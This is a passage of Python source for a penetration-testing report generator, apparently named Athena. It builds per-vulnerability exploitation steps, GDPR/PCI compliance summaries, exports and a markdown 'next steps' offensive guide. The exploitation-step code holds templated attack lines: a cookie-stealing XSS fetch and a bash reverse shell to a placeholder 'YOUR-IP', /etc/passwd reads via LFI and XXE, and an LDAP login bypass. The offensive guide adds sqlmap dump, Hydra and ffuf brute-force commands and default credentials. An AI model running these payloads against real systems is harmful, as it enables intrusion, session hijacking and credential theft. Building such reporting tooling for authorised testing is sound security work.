                    'vulnerabilities': len(critical),
                    'timeline': '24-48 Hours',
                    'actions': ['Patch high-impact injections', 'Reset compromised credentials']
                },
                {
                    'phase': 2,
                    'name': 'Priority Hardening',
                    'vulnerabilities': len(high),
                    'timeline': '7 Days',
                    'actions': ['Update vulnerable libraries', 'Configure security headers']
                }
            ]
        }

    def _generate_vulnerability_details(self, vulnerabilities: List[Dict]) -> Dict:
        """Generate detailed explanations, attack techniques, attacker gains, and affected asset tracking.
        
        Each vulnerability includes URL-specific exploitation steps with actual payloads.
        """
        details = {}
        generic = {
            'description': 'A security weakness was identified on the target that an attacker can leverage to compromise the application or its data.',
            'attack_techniques': [
                '1. Confirm the finding with Burp Suite by replaying the request that triggered it.',
                '2. Research the specific technology/version involved for known public exploits (search CVE databases and exploit-db).',
                '3. Chain the finding with other weaknesses (e.g., disclosure -> LFI -> RCE) to maximize impact.',
                '4. Validate impact with a controlled proof-of-concept before any destructive action.',
            ],
            'attacker_gains': 'A foothold or information advantage that an attacker chains with other findings to reach data theft or system compromise.',
            'tools': ['Burp Suite', 'nuclei', 'nmap NSE', 'Exploit-DB'],
        }

        def _kb_for(vtype: str) -> Dict[str, Any]:
            for key, canonical in ATTACK_KB_MAP:
                if key in vtype:
                    return ATTACK_KB[canonical]
            return generic

        # Remediation lookup so every type carries its fix + timeline.
        # The fix comes from FIX_KB for the type itself (deterministic), the
        # timeline from the worst severity this class has in the report.
        _recs = {r.get('issue', ''): r for r in self.generate_recommendations(vulnerabilities)}
        def _rec_for(vtype: str, sev: str):
            _issue, _fix = resolve_fix(vtype)
            _tl = (_recs.get(_issue) or {}).get('timeline')
            if not _tl:
                _tl = {'CRITICAL': 'Immediate', 'HIGH': 'Urgent',
                       'MEDIUM': 'Scheduled', 'LOW': 'Scheduled',
                       'INFO': 'Scheduled'}.get(str(sev).upper(), 'Scheduled')
            return {'recommendation': _fix, 'timeline': _tl}

        for vuln in vulnerabilities or []:
            if not isinstance(vuln, dict):
                continue
            vtype = vuln.get('type', 'General Finding')
            confirmed_url = vuln.get('url', '')
            payload = vuln.get('payload', '')
            # Every row carries a repro command even when the scanner saw
            # no detection payload: `payload` stays the true detection
            # payload (techniques branch on it), `repro` is what the row
            # and disclosure branches display.
            repro = payload or (f'curl -sk "{confirmed_url}"'
                                if confirmed_url else '')
            sev = str(vuln.get('severity', 'UNKNOWN'))

            if vtype not in details:
                kb = _kb_for(vtype)
                url_specific_techniques = self._generate_url_specific_techniques(
                    kb['attack_techniques'], confirmed_url, payload, vtype,
                    verification=vuln.get('verification'),
                )
                rec = _rec_for(vtype, sev)
                details[vtype] = {
                    'description': kb['description'],
                    'attack_techniques': url_specific_techniques,
                    'attacker_gains': kb['attacker_gains'],
                    'tools': kb['tools'],
                    'assets_affected': [],
                    'severity': sev,
                    'remediation': rec.get('recommendation', ''),
                    'remediation_steps': fix_steps(rec.get('recommendation', '')),
                    'timeline': rec.get('timeline', 'Scheduled'),
                    'confirmed_findings': [],
                    'verified_count': 0,
                    'unverified_count': 0,
                }

            if confirmed_url and confirmed_url not in details[vtype]['assets_affected']:
                details[vtype]['assets_affected'].append(confirmed_url)

            verification = vuln.get('verification')
            vstatus = (str(verification.get('status') or '')
                       if isinstance(verification, dict) else '')
            verified = bool(vuln.get('verified')) or vstatus.lower() in (
                'confirmed', 'success')
            vstat = str(vuln.get('verification_status') or '')
            if not vstat:
                vstat = 'confirmed' if verified else 'unverified'
            # Exploitation-runner inconclusive stays inconclusive — never
            # presented as a full finding; the HTML groups it separately.
            if vstatus.lower() == 'inconclusive' or vstat.lower() == 'inconclusive':
                vstat = 'inconclusive'
                verified = False
            if verified:
                details[vtype]['verified_count'] += 1
            else:
                details[vtype]['unverified_count'] += 1
            ev = vuln.get('evidence')
            try:
                ev_str = (', '.join(f'{k}={v}' for k, v in list(ev.items())[:4])
                          if isinstance(ev, dict) and ev else '')
            except Exception:
                ev_str = ''
            details[vtype]['confirmed_findings'].append({
                'url': confirmed_url,
                'payload': repro,
                'description': vuln.get('description', ''),
                'verified': verified,
                'verification_status': vstat,
                'confidence': str(vuln.get('confidence', 'medium' if verified else 'low')),
                'evidence': ev_str,
                'verification_detail': (
                    ((verification.get('evidence') or {}).get('description', '')
                     if isinstance(verification.get('evidence'), dict)
                     else (str(verification.get('evidence') or '')
                           if verification.get('evidence') else ''))
                    if isinstance(verification, dict) else ''),
                # How the row was proven - the report renders it as a Proof
                # line so a reader can replay the recipe themselves.
                'proof_kind': (str(verification.get('proof_kind') or '')
                               if isinstance(verification, dict) else ''),
                'verification_by': (str(verification.get('by') or '')
                                    if isinstance(verification, dict) else ''),
                'verification_recipe': (str(verification.get('recipe') or '')
                                        if isinstance(verification, dict) else ''),
            })

        return details

    @staticmethod
    def _verification_lines(verification: Optional[Dict]) -> List[str]:
        """Markdown lines for Athena's automated verification evidence.

        Only a *confirmed* result qualifies.  ``possible`` and ``inconclusive``
        attempts are not proof, and the operator-facing manual steps built on
        top of this must never be framed as verified.
        """
        if not isinstance(verification, dict):
            return []
        status = str(verification.get('status') or '').strip()
        if status.lower() not in ('confirmed', 'success'):
            return []

        lines = [f"**Automated verification (Athena):** {status.upper()}"]
        evidence = verification.get('evidence')
        if isinstance(evidence, dict):
            description = evidence.get('description') or evidence.get('detail')
            if description:
                lines.append(f"**Evidence:** {description}")
            if evidence.get('payload'):
                lines.append(f"**Evidence payload:** `{evidence.get('payload')}`")
        elif isinstance(evidence, str) and evidence.strip():
            lines.append(f"**Evidence:** {evidence.strip()}")
        return lines

    def _generate_url_specific_techniques(self, base_techniques: List[str], 
                                          url: str, payload: str, vtype: str,
                                          verification: Optional[Dict] = None) -> List[str]:
        """Generate URL-specific exploitation steps with actual payloads."""
        prefix = self._verification_lines(verification)
        if not url:
            return prefix + list(base_techniques)
        
        parsed = urllib.parse.urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
        path = parsed.path
        params = urllib.parse.parse_qs(parsed.query)
        
        techniques = []
        
        # Generate specific commands based on vulnerability type
        if 'SQL Injection' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Manual test:** Open `{url}` in browser or Burp Suite to verify the injection point")
                techniques.append(f"**sqlmap command:** `sqlmap -u \"{url}\" --batch --dbs --dump`")
                techniques.append(f"**Extract databases:** `sqlmap -u \"{url}\" --batch --dbs`")
                techniques.append(f"**Dump specific table:** `sqlmap -u \"{url}\" --batch -T users --dump`")
            else:
                techniques.append(f"**Test with:** `sqlmap -u \"{base_url}{path}?id=1\" --batch --dbs`")
        
        elif 'SSRF' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Verify with curl:** `curl -v \"{url}\"`")
                techniques.append(f"**Cloud metadata test:** `curl -v \"{base_url}{path}?{list(params.keys())[0] if params else 'url'}=http://169.254.169.254/latest/meta-data/\"`")
            else:
                techniques.append(f"**Test with:** `curl -v \"{base_url}{path}?url=http://127.0.0.1\"`")
        
        elif 'XSS' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Cookie theft:** Inject `<script>fetch(\"http://YOUR-IP/c?c=\"+document.cookie)</script>`")
                techniques.append(f"**Session hijack:** `curl -H \"Cookie: session=STOLEN\" {url}`")
        
        elif 'LFI' in vtype or 'Path Traversal' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Read passwd:** `curl \"{base_url}{path}?{list(params.keys())[0] if params else 'page'}=../../../../etc/passwd\"`")
                techniques.append(f"**PHP source:** `curl \"{base_url}{path}?{list(params.keys())[0] if params else 'page'}=php://filter/convert.base64-encode/resource=config.php\"`")
        
        elif 'Command Injection' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Verify:** `curl \"{url}\"`")
                techniques.append(f"**Reverse shell:** `; bash -i >& /dev/tcp/YOUR-IP/4444 0>&1`")
        
        elif 'XXE' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Extract files:** Send POST with `<!DOCTYPE x [<!ENTITY f SYSTEM \"file:///etc/passwd\">]>`")
        
        elif 'CRLF Injection' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Header injection:** `curl -v \"{base_url}{path}?{list(params.keys())[0] if params else 'url'}=%0d%0aSet-Cookie:%20admin=true\"`")
        
        elif 'Open Redirect' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**OAuth theft:** `https://target.com{path}?redirect=https://attacker.com/`")
        
        elif 'CSRF' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            techniques.append(f"**Exploit:** Create a malicious page with auto-submitting form targeting this URL")
            techniques.append(f"**Test with:** Burp Suite -> Intruder -> Repeater")
        
        elif 'LDAP Injection' in vtype:
            techniques.append(f"**Target URL:** `{url}`")
            if payload:
                techniques.append(f"**Detected payload:** `{payload}`")
                techniques.append(f"**Bypass auth:** Inject `*)(uid=*))(|(uid=*` to bypass login")

        elif 'phpinfo' in vtype.lower():
            techniques.append(f"**Target URL:** `{url}`")
            # Hoisted: backslashes inside an f-string EXPRESSION are a
            # SyntaxError before Python 3.12 (CI parses on 3.11).
            _repro = payload or f'curl -sk "{url}" | grep -i -m3 "php version"'
            techniques.append(f"**Reproduce:** `{_repro}`")
            techniques.append(f"**Harvest:** scopes, env vars, paths and loaded extensions feed version-specific CVE targeting (`Server`, `phpinfo()` -> public CVE match)")
            techniques.append(f"**Fix:** remove the phpinfo script from production; block `info.php/phpinfo.php` at the web server")

        elif 'sensitive' in vtype.lower() or 'exposed' in vtype.lower():
            techniques.append(f"**Target URL:** `{url}`")
            _repro = payload or f'curl -sk "{url}" -o proof.dat && file proof.dat'
            techniques.append(f"**Reproduce:** `{_repro}`")
            techniques.append(f"**Harvest:** download and grep for credentials, keys and internal paths; pair versions with public CVEs")
            techniques.append(f"**Fix:** remove the exposed file from web root; deny dotfiles/backups at the web server")

        elif 'directory listing' in vtype.lower():
            techniques.append(f"**Target URL:** `{url}`")
            _repro = payload or f'curl -sk "{url}" | grep -i -m5 "index of\\|href"'
            techniques.append(f"**Reproduce:** `{_repro}`")
            techniques.append(f"**Harvest:** enumerate listed files; direct-fetch sensitive extensions and backup variants (`.bak/.old/~/.swp`)")
            techniques.append(f"**Fix:** disable autoindex / directory browsing on the web server")

        else:
            # Use base techniques with URL context
            techniques = [f"**Target URL:** `{url}`"] + base_techniques
        
        return prefix + techniques

    def _generate_compliance_summary(self, vulnerabilities: List[Dict], results: Dict) -> Dict:
        """Map detected findings onto GDPR Art. 32 and PCI DSS requirements.

        Written for a pentester, not a auditor: every entry says which
        clause, which finding triggered it, what the exposure actually is
        and what closes it.  It deliberately never claims certification or
        PASS - Athena runs an automated technical scan, it does not perform
        a compliance assessment.
        """
        gdpr_issues: List[str] = []
        pci_issues: List[str] = []
        results = results if isinstance(results, dict) else {}

        # GDPR Art. 32 relevance: a weakness that lets someone read or alter
        # personal data in transit, at rest, or in the app itself.
        gdpr_keys = ('XSS', 'Injection', 'Authentication', 'CSRF', 'IDOR',
                     'Insecure Deserialization', 'Directory Listing',
                     'Exposed', 'Security Header')

        for v in vulnerabilities or []:
            if not isinstance(v, dict):
                continue
            vtype = v.get('type', '') or ''
            url = str(v.get('url') or '').strip()
            where = f' on {url}' if url else ''
            issue, fix = resolve_fix(vtype)
            short_fix = (fix.split('. ')[0].rstrip('.') + '.') if fix else ''

            if any(k in vtype for k in gdpr_keys):
                gdpr_issues.append(
                    f"Art. 32(1)(b) - integrity & confidentiality at risk: "
                    f"{vtype}{where}. {short_fix}")

            if 'SQL Injection' in vtype:
                pci_issues.append(
                    f"Req 6.5.1 - SQL injection{where}: unparameterised "
                    f"queries let an attacker read/alter data. {short_fix} "
                    f"Confirm whether cardholder data is in scope.")
            if 'Authentication' in vtype or 'Weak Credentials' in vtype:
                pci_issues.append(
                    f"Req 8.2/8.3 - weak authentication{where}: enforce MFA, "
                    f"a banned-password list and lockout. {short_fix}")

        # Check for encrypted communication
        target = results.get('target', '') or ''
        if isinstance(target, str) and target.startswith('http://'):
            gdpr_issues.append(
                "Art. 32(1) - data sent in cleartext (HTTP): no transport "
                "protection for personal data. Redirect to HTTPS and enable "
                "HSTS.")
            pci_issues.append(
                "Req 4.1 - plaintext transport: serve the whole site over "
                "TLS 1.2+ and send Strict-Transport-Security.")

        if gdpr_issues:
            gdpr_status = 'NON-COMPLIANT'
            gdpr_meaning = (
                "Automated scan found technical weaknesses that map to the "
                "Art. 32 duty to protect personal data. Fix the items above "
                "and re-scan; this is a technical finding, not a legal "
                "determination.")
        else:
            gdpr_status = 'NOT_ASSESSED'
            gdpr_meaning = (
                "No GDPR-relevant weakness was seen by the automated checks. "
                "That is NOT a pass: Athena scanned technical controls only, "
                "and a manual compliance assessment is still required.")

        if pci_issues:
            pci_status = 'FAIL'
            pci_meaning = (
                "Automated scan found weaknesses that PCI DSS would fail "
                "during a QSA review. Fix them before any assessment; scope "
                "determination (CDE, cardholder data flows) is a manual, "
                "QSA-led step.")
        else:
            pci_status = 'NOT_ASSESSED'
            pci_meaning = (
                "No PCI DSS-relevant issue was detected by automated checks. "
                "That is NOT a pass - scope and control testing still need a "
                "manual assessment by a qualified assessor.")

        return {
            'gdpr_assessment': {
                'status': gdpr_status,
                'standard': 'GDPR Art. 32 - security of processing',
                'scope': ('Athena automated technical scan only - no data-flow '
                          'mapping and no DPO/legal review.'),
                'findings': (list(dict.fromkeys(gdpr_issues)) or [
                    'No GDPR-relevant issues detected by automated checks; '
                    'a manual compliance assessment is still required.']),
                'what_this_means': gdpr_meaning,
                'status_explained': (
                    "'NON-COMPLIANT' = at least one finding in this scan maps "
                    "to an Article 32 duty, so the technical controls are not "
                    "adequate yet. Fix the findings, re-scan, and the status "
                    "re-evaluates."
                    if gdpr_issues else
                    "'NOT_ASSESSED' = nothing the scanner tests was flagged. "
                    "It is NOT a pass: Article 32 was never assessed as a "
                    "whole, so the honest wording is 'no technical issue "
                    "found in this scan'."),
                'in_plain_words': (
                    "If a client asks 'are we GDPR Article 32 compliant?' "
                    "answer: 'Not yet - the scan found weaknesses that would "
                    "let an attacker read or change personal data. Each one "
                    "has a specific fix; after we apply them and re-scan, we "
                    "hand the result to your DPO for the full assessment.'"
                    if gdpr_issues else
                    "If a client asks 'are we GDPR Article 32 compliant?' "
                    "answer: 'Our automated scan found no technical weakness "
                    "that maps to it, but a scanner cannot certify "
                    "compliance - your DPO still has to sign that off.'"),
                'next_steps': ([
                    'Step 1 - Apply the fix listed for each finding above '
                    '(they are written as numbered steps).',
                    'Step 2 - Re-scan the same target; the finding must be '
                    'gone, not just lower in severity.',
                    'Step 3 - Hand the result to your DPO/auditor to confirm '
                    'scope and the non-technical Art. 32 controls.',
                ] if gdpr_issues else [
                    'Step 1 - Run a manual gap assessment against Art. 32 / '
                    'Art. 5 with your DPO (automated checks cover technical '
                    'controls only).',
                    'Step 2 - Schedule a re-scan after any code or '
                    'infrastructure change.',
                ]),
            },
            'pci_dss_assessment': {
                'status': pci_status,
                'standard': 'PCI DSS Req 6.2/6.5 (secure coding) and Req 8 '
                            '(access control)',
                'scope': ('Athena automated technical scan only - CDE scope, '
                          'segmentation and control testing require a QSA.'),
                'findings': (list(dict.fromkeys(pci_issues)) or [
                    'No PCI DSS-relevant issues detected by automated checks; '
                    'a manual compliance assessment is still required.']),
                'what_this_means': pci_meaning,
                'status_explained': (
                    "'FAIL' = a finding here maps to a requirement a QSA "
                    "would fail (SQL injection under Req 6, weak auth under "
                    "Req 8). Fix it before any assessment is scheduled."
                    if pci_issues else
                    "'NOT_ASSESSED' = this scan found no PCI-relevant issue. "
                    "It is NOT a pass: cardholder-data scope and control "
                    "testing are manual and QSA-led."),
                'in_plain_words': (
                    "If a client asks 'does this pass PCI DSS?' answer: "
                    "'No - the scan found weaknesses that an assessor would "
                    "fail. Fix them, re-scan, then a QSA decides scope and "
                    "signs off.'"
                    if pci_issues else
                    "If a client asks 'does this pass PCI DSS?' answer: "
                    "'The scan found no PCI-relevant weakness, but only a "
                    "QSA can assess PCI DSS - this is not a pass.'"),
                'next_steps': ([
                    'Step 1 - Apply the fix listed for each finding above.',
                    'Step 2 - Re-scan to confirm the finding is gone.',
                    'Step 3 - Ask a QSA whether the affected systems sit in '
                    'the cardholder-data environment (CDE) and to validate '
                    'the remaining requirements.',
                ] if pci_issues else [
                    'Step 1 - Plan a manual assessment with a QSA; automated '
                    'checks cover only a subset of the requirements.',
                ]),
            },
        }

    def _dedup_vulnerabilities(self, vulnerabilities: List[Dict]) -> List[Dict]:
        """Severity-sorted, (type, url)-deduplicated copy of the findings.

        Returns a new list: the caller's data is never reordered in place.
        """
        seen = set()
        deduplicated = []

        # A single None (failed merge upstream) used to kill the whole
        # report with AttributeError - drop non-dicts, log, continue.
        clean = [v for v in (vulnerabilities or []) if isinstance(v, dict)]
        if len(clean) != len(vulnerabilities or []):
            logging.getLogger(__name__).debug(
                'dedup dropped %d non-dict finding(s)',
                len(vulnerabilities or []) - len(clean))

        # Sort by severity (CRITICAL first)
        severity_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3, 'INFO': 4}
        ordered = sorted(
            clean,
            key=lambda x: severity_order.get(x.get('severity', 'INFO'), 5),
        )

        for vuln in ordered:
            key = (vuln.get('type'), vuln.get('url'))
            if key not in seen:
                seen.add(key)
                deduplicated.append(vuln)

        return deduplicated

    def _filter_important_vulnerabilities(self, vulnerabilities: List[Dict]) -> List[Dict]:
        """Filter and deduplicate vulnerabilities for auditor clarity."""
        return self._dedup_vulnerabilities(vulnerabilities)[:self.MAX_REPORT_FINDINGS]

    def _deduplicate_exploitation_results(self, results: List[Dict]) -> List[Dict]:
        """Cleanup exploitation logs for the report.

        Accepts both the raw handler status (``SUCCESS``/``CONFIRMED``) and
        the runner's classification (``confirmed``): either way the entry
        represents a demonstrated vulnerability.  ``possible`` and
        ``inconclusive`` attempts are not demonstrations and are dropped.
        """
        seen = set()
        unique = []
        for res in results or []:
            if not isinstance(res, dict):
                continue
            status = str(res.get('status') or '').strip().upper()
            key = (res.get('type'), res.get('url'))
            if key not in seen and status in ('SUCCESS', 'CONFIRMED'):
                seen.add(key)
                unique.append(res)
        return unique

    def export_to_csv(self, results: Dict[str, Any], filename: str) -> None:
        """Export vulnerabilities to standard CSV."""
        vulns = results.get('vulnerabilities', [])
        with open(filename, 'w', newline='', encoding='utf-8') as f:
            writer = csv.DictWriter(f, fieldnames=['Type', 'Severity', 'URL', 'Description'])
            writer.writeheader()
            for v in vulns or []:
                if not isinstance(v, dict):
                    continue
                writer.writerow({
                    'Type': mask_paths(v.get('type', '')),
                    'Severity': v.get('severity', ''),
                    'URL': mask_paths(v.get('url', '')),
                    'Description': mask_paths(v.get('description', ''))
                })

    def export_to_sarif(self, results: Dict[str, Any], filename: str) -> None:
        """Export vulnerabilities to SARIF 2.1.0 (VS Code / GitHub code scanning)."""
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(build_sarif(
                mask_paths(results.get('target', 'unknown')),
                mask_paths_deep(results.get('vulnerabilities', []) or []),
            ), f, indent=2, default=str)

    def export_to_xml(self, results: Dict[str, Any], filename: str) -> None:
        """Export results to XML."""
        root = ET.Element("audit_results")
        target = ET.SubElement(root, "target")
        target.text = mask_paths(results.get('target', 'unknown'))
        
        vulns_elem = ET.SubElement(root, "findings")
        for v in results.get('vulnerabilities', []) or []:
            if not isinstance(v, dict):
                continue
            v_elem = ET.SubElement(vulns_elem, "finding")
            for key, val in v.items():
                child = ET.SubElement(v_elem, key)
                child.text = mask_paths(str(val))
        
        
        ET.ElementTree(root).write(filename)

    def generate_offensive_guide(self, results: Dict[str, Any]) -> str:
        """Generate a markdown guide on next offensive testing steps based on findings."""
        results = results if isinstance(results, dict) else {}
        target = results.get('target', 'Unknown') or 'Unknown'
        if not isinstance(target, str):
            target = str(target)
        vulns = results.get('vulnerabilities', []) or []
        discovery = results.get('discovery', {}) or {}
        if not isinstance(discovery, dict):
            discovery = {}
        target_domain = target.replace('https://', '').replace('http://', '').split('/')[0].split(':')[0]

        md = [f"# Next Steps Guide: {target}", ""]
        md.append("This guide outlines explicit next steps for a penetration tester to manually verify and exploit the findings.")
        md.append("Each section lists the exact tools and commands to run.")
        md.append("")

        # ------------------------------------------------------------------
        # 1. Admin Panels & High-Value Targets (cPanel, Webmail, WHM)
        # ------------------------------------------------------------------
        admin_panels = discovery.get('admin_panels', []) or []
        if admin_panels:
            md.append("## 1. HIGH-VALUE TARGETS: Admin Panels & Webmail")
            md.append("**These are priority targets - compromise here gives admin access:**")
            md.append("")
            for panel in admin_panels:
                if not isinstance(panel, dict):
                    continue
                panel_type = panel.get('panel_type', 'UNKNOWN')
                url = panel.get('url', '')
                status = panel.get('status', '')
                md.append(f"- **[{panel_type}]** `{url}` (HTTP {status})")
            md.append("")
            
            md.append("**Attack strategies for admin panels:**")
            md.append("")
            md.append("### cPanel / WHM")
            md.append("- Default port: 2083 (cPanel), 2087 (WHM)")
            md.append("- Try default credentials: `root:password`, `admin:admin`")
            md.append("- Use `hydra` for SSH bruteforce if port 22 is open")
            md.append("- Check for backup file download vulnerabilities")
            md.append("")
            md.append("### Webmail")
            md.append("- Roundcube: `/webmail/` or `/roundcube/`")
            md.append("- SquirrelMail: `/squirrelmail/` or `/webmail2/`")
            md.append("- Horde: `/horde/` or `/imp/`")
            md.append("- Try common credentials: `admin@domain:password`, `user@domain:password`")
            md.append("- Check for IMAP/POP3 bruteforce on port 993/995")
            md.append("")
            md.append("### phpMyAdmin")
            md.append("- Try MySQL root credentials: `root:`, `root:root`, `root:password`")
            md.append("- Check for SQL injection in login form")
            md.append("- Look for exposed phpMyAdmin configuration files")
            md.append("")

        # ------------------------------------------------------------------
        # 2. Credential Bruteforcing / Spraying
        # ------------------------------------------------------------------
        login_forms = discovery.get('login_forms', []) or []
        if login_forms:
            md.append("## 2. Credential Bruteforcing / Spraying")
            md.append("Login forms were discovered. Follow these steps to attempt credential attacks:")
            md.append("")
            for i, form in enumerate(login_forms, 1):
                if not isinstance(form, dict):
                    continue
                form_url = form.get('url', '') or ''
                form_type = form.get('form_type', 'unknown')
                source = form.get('source', '')
                inputs = [inp.get('name') for inp in (form.get('inputs', []) or [])
                          if isinstance(inp, dict) and inp.get('name')]
                priority = form.get('priority', 'medium')
                
                md.append(f"### Target {i}: `{form_url}`")
                md.append(f"- **Type**: {form_type} | **Source**: {source} | **Priority**: {priority}")
                md.append(f"- **Detected parameters**: `{'`, `'.join(inputs) if inputs else '(none detected)'}`")
                md.append("")
                md.append("**Step-by-step:**")
                md.append("")
                md.append("1. **Manual recon with Burp Suite**")
                md.append("   - Open Burp Suite → Proxy → Intercept is on")
                md.append("   - Submit the form once and inspect the POST body in Burp")
                md.append("   - Right-click the request → Send to Intruder (Ctrl+I)")
                md.append("   - Set positions on the username and password fields")
                md.append("   - Payloads tab → Load wordlist (e.g. `/usr/share/seclists/Usernames/top-usernames-shortlist.txt`)")
                md.append("   - Start attack and filter responses by length/status code")
                md.append("")
                md.append("2. **Automated bruteforce with Hydra**")
                md.append("   ```bash")
                md.append(f"   hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \\")
                md.append(f"         -P /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt \\")
                md.append(f"         {form_url.split('://')[-1].split('/')[0]} http-post-form \"{form_url}:{inputs[0] if inputs else 'user'}=^USER^&{inputs[1] if len(inputs) > 1 else 'pass'}=^PASS^:F=incorrect\"")
                md.append("   ```")
                md.append("")
                md.append("3. **Alternate: FFuF for form bruteforce**")
                md.append("   ```bash")
                md.append(f"   ffuf -w /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt \\")
                md.append(f"        -X POST -d \"{inputs[0] if inputs else 'user'}=admin&{inputs[1] if len(inputs) > 1 else 'pass'}=FUZZ\" \\")
                md.append(f"        -H \"Content-Type: application/x-www-form-urlencoded\" \\")
                md.append(f"        -u {form_url} -fc 401,403")
                md.append("   ```")
                md.append("")
                md.append("4. **Capture traffic with Wireshark / tcpdump** (to analyse auth flow)")
                md.append("   ```bash")
                md.append(f"   sudo tcpdump -i eth0 host {target_domain} -w auth_capture.pcap")
                md.append("   # Then open auth_capture.pcap in Wireshark and filter: http.request.method == POST")
                md.append("   ```")
                md.append("")
                md.append("5. **Credential spraying across subdomains**")
                md.append("   - Use the same password with multiple usernames to avoid lockout")
                md.append("   - Tool: `spray.sh` or `kerbrute` for Active Directory environments")
                md.append("")

        # ------------------------------------------------------------------
        # 3. Subdomain Enumeration & Review
        # ------------------------------------------------------------------
        subdomains = discovery.get('subdomains', []) or []
        if not isinstance(subdomains, list):
            subdomains = []
        subdomains = [s for s in subdomains if isinstance(s, str) and s]
        if subdomains:
            md.append("## 3. Subdomain Enumeration & Review")
            md.append("The following subdomains were discovered. Investigate each with these steps:")
            md.append("")
            for sub in subdomains[:10]:
                md.append(f"- `{sub}`")
            if len(subdomains) > 10:
                md.append(f"- ... and {len(subdomains)-10} more.")
            md.append("")
            md.append("**Step-by-step for each subdomain:**")
            md.append("")
            md.append("1. **Probe with curl** to check HTTP response")
            md.append("   ```bash")
            md.append(f"   curl -s -I https://{subdomains[0].replace('https://','').replace('http://','').split('/')[0]} | head -20")
            md.append("   ```")
            md.append("")
            md.append("2. **Port scan with Nmap**")
            md.append("   ```bash")
            md.append(f"   nmap -sV -sC -p- --min-rate=1000 {target_domain} -oN subdomain_scan.txt")
            md.append("   ```")
            md.append("")
            md.append("3. **Technology fingerprint with WhatWeb**")
            md.append("   ```bash")
            md.append(f"   whatweb {target_domain} --aggression=3")
            md.append("   ```")
            md.append("")
            md.append("4. **Capture HTTP traffic with Wireshark**")
            md.append("   ```bash")
            md.append(f"   sudo tcpdump -i eth0 -w subdomain_traffic.pcap host {target_domain}")
            md.append("   # Analyse in Wireshark with: http.request || http.response")
            md.append("   ```")
            md.append("")
            md.append("5. **Directory busting with Gobuster/FFuF** on each responding subdomain")
            md.append("   ```bash")
            md.append(f"   gobuster dir -u https://{subdomains[0].replace('https://','').replace('http://','').split('/')[0]} \\")
            md.append("        -w /usr/share/seclists/Discovery/Web-Content/common.txt -t 50")
            md.append("   ```")
            md.append("")
            md.append("6. **SSL/TLS inspection with OpenSSL**")
            md.append("   ```bash")
            md.append(f"   openssl s_client -connect {target_domain}:443 -servername {target_domain} 2>&1 | openssl x509 -text")
            md.append("   ```")
            md.append("")

        # ------------------------------------------------------------------
        # 4. Port Scanning & Service Enumeration
        # ------------------------------------------------------------------
        open_ports = discovery.get('ports', []) or []
        if not isinstance(open_ports, list):
            open_ports = []
        # Normalize: ports may be ints or dicts with a 'port' key.
        ports: list = []
        for _p in open_ports:
            if isinstance(_p, int):
                ports.append(_p)
            elif isinstance(_p, dict) and isinstance(_p.get('port'), int):
                ports.append(_p.get('port'))
            elif isinstance(_p, str) and _p.isdigit():
                ports.append(int(_p))
        if ports:
            md.append("## 4. Port Scanning & Service Enumeration")
            md.append("The following open ports were detected. Perform deep reconnaissance on each:")
            md.append("")

            port_recon_tools = {
                21: {'service': 'FTP', 'recon_cmds': 'nmap -p 21 --script ftp-anon,ftp-bounce,ftp-vsftpd-backdoor -sV <target>', 'tools': 'Hydra/Medusa for bruteforce, FileZilla for anonymous access, Wireshark to capture FTP credentials in plaintext'},
                22: {'service': 'SSH', 'recon_cmds': 'nmap -p 22 --script ssh-auth-methods,ssh2-enum-algos -sV <target>', 'tools': 'Hydra for bruteforce, ssh-audit for cipher review, nc/ncat for banner grab'},
                23: {'service': 'Telnet', 'recon_cmds': 'nmap -p 23 --script telnet-ntlm-info -sV <target>', 'tools': 'Hydra for bruteforce, Wireshark to capture plaintext telnet traffic'},
                25: {'service': 'SMTP', 'recon_cmds': 'nmap -p 25 --script smtp-commands,smtp-enum-users,smtp-vuln-cve2010-4344 -sV <target>', 'tools': 'swaks/sendmail for email sending, ncat for manual SMTP conversation'},
                53: {'service': 'DNS', 'recon_cmds': 'nmap -p 53 --script dns-zone-transfer,dns-brute -sV <target>', 'tools': 'dig, nslookup, dnsrecon, Wireshark for DNS traffic analysis'},
                80: {'service': 'HTTP', 'recon_cmds': 'nmap -p 80 --script http-enum,http-headers,http-methods,http-webdav-scan -sV <target>', 'tools': 'curl for manual probing, gobuster/ffuf for dir busting, whatweb for fingerprinting, nikto for vuln scan, Wireshark for HTTP traffic capture'},
                110: {'service': 'POP3', 'recon_cmds': 'nmap -p 110 --script pop3-capabilities -sV <target>', 'tools': 'Hydra for bruteforce, ncat for manual POP3 commands'},
                143: {'service': 'IMAP', 'recon_cmds': 'nmap -p 143 --script imap-capabilities -sV <target>', 'tools': 'Hydra for bruteforce, ncat for manual IMAP commands'},
                389: {'service': 'LDAP', 'recon_cmds': 'nmap -p 389 --script ldap-rootdse -sV <target>', 'tools': 'ldapsearch, JXplorer, Wireshark for LDAP query analysis'},
                443: {'service': 'HTTPS', 'recon_cmds': 'nmap -p 443 --script http-enum,http-headers,http-methods,ssl-enum-ciphers,ssl-heartbleed -sV <target>', 'tools': 'curl/wget for probes, gobuster/ffuf, whatweb, nikto, testssl.sh, sslyze, Wireshark for TLS handshake analysis'},
